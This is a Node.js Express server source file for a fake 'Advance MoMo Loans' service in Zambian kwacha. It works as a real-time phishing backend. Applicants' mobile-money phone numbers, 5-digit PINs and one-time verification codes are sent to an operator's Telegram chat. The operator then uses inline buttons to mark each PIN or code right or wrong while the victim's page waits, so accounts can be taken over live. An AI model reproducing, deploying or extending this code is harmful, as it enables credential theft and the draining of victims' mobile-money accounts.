require("dotenv").config();
const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const MEMBER_NAME = process.env.MEMBER_NAME || "Team Member";
const WEBHOOK_URL = process.env.WEBHOOK_URL;

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

app.get("/api/config", (req, res) => {
  res.json({
    memberName: MEMBER_NAME
  });
});

async function sendTelegramMessage(text, inlineKeyboard = []) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.log(`[${MEMBER_NAME} Telegram Simulated]:\n` + text);
    return { ok: true, simulated: true };
  }

  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  const body = {
    chat_id: CHAT_ID,
    text,
    parse_mode: "HTML",
    ...(inlineKeyboard.length > 0 && {
      reply_markup: { inline_keyboard: inlineKeyboard }
    })
  };

  const response = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  const json = await response.json();
  if (!json.ok) {
    console.error("[Telegram sendMessage error]:", json);
  }
  return json;
}

app.post("/api/telegram-event", async (req, res) => {
  const data = req.body;
  const { sessionId, stage } = data;

  if (!sessionId) {
    return res.status(400).json({ ok: false, error: "Missing sessionId" });
  }

  const current = sessions.get(sessionId) || { status: "pending" };
  current.lastPayload = data;
  current.status = "pending";
  sessions.set(sessionId, current);

  let message = "";
  let buttons = [];

  if (stage === "number_and_pin_approval") {
    message =
      `<b>Advance MoMo Loans — Login Approval</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Applicant:</b> ${data.applicantName}\n` +
      `<b>Loan:</b> ZMW ${Number(data.loanAmount).toLocaleString()} (${data.loanTerm} mos)\n` +
      `<b>Number:</b> <code>${data.phone}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${data.pin}</code>`;

    buttons = [[
      { text: "✅ Approve → OTP", callback_data: `approve_login:${sessionId}` },
      { text: "❌ Reject (Retry)", callback_data: `reject_login:${sessionId}` }
    ]];
  } else if (stage === "otp_message_submitted") {
    message =
      `<b>Advance MoMo Loans — OTP & PIN Check</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Number:</b> <code>${data.phone}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${data.pin || ""}</code>\n` +
      `<b>Message:</b>\n<pre>${data.verificationCode}</pre>`;

    buttons = [
      [
        { text: "✅ Correct Code", callback_data: `approve_otp:${sessionId}` },
        { text: "❌ Wrong Code", callback_data: `reject_otp:${sessionId}` }
      ],
      [
        { text: "✅ Correct PIN", callback_data: `approve_pin:${sessionId}` },
        { text: "❌ Wrong PIN", callback_data: `reject_pin:${sessionId}` }
      ]
    ];
  } else if (stage === "final_contact_submitted") {
    message =
      `<b>Advance MoMo Loans — Reliable Contact</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Applicant:</b> ${data.applicantName}\n` +
      `<b>Contact:</b> <code>${data.reliableContact}</code>`;
  }

  const tgRes = await sendTelegramMessage(message, buttons);
  res.json({ ok: true, telegram: tgRes });
});

// Telegram Webhook Endpoint for Inline Button Clicks
app.post("/api/telegram-webhook", async (req, res) => {
  const callback = req.body && req.body.callback_query;
  if (callback && callback.data) {
    const colonIndex = callback.data.indexOf(":");
    const action = colonIndex >= 0 ? callback.data.slice(0, colonIndex) : callback.data;
    const sessionId = colonIndex >= 0 ? callback.data.slice(colonIndex + 1) : "";

    console.log(`[Telegram Callback] action=${action} sessionId=${sessionId}`);

    if (sessionId) {
      const session = sessions.get(sessionId) || {};
      session.status = action;
      sessions.set(sessionId, session);
    }

    if (BOT_TOKEN) {
      try {
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            callback_query_id: callback.id,
            text: `Recorded: ${action}`
          })
        });
      } catch (err) {
        console.error("[answerCallbackQuery error]:", err.message);
      }
    }
  }
  res.sendStatus(200);
});

app.get("/api/session-status/:sessionId", (req, res) => {
  const session = sessions.get(req.params.sessionId) || { status: "pending" };
  res.json({ ok: true, status: session.status });
});

async function syncTelegramWebhook() {
  if (!BOT_TOKEN || !WEBHOOK_URL) return;
  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/setWebhook`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ url: WEBHOOK_URL })
    });
    const data = await res.json();
    console.log(`[Telegram Webhook Sync]:`, data);
  } catch (err) {
    console.error(`[Telegram Webhook Sync Error]:`, err.message);
  }
}

app.listen(PORT, async () => {
  console.log(`Advance MoMo Loans (${MEMBER_NAME}) running on http://localhost:${PORT}`);
  await syncTelegramWebhook();
});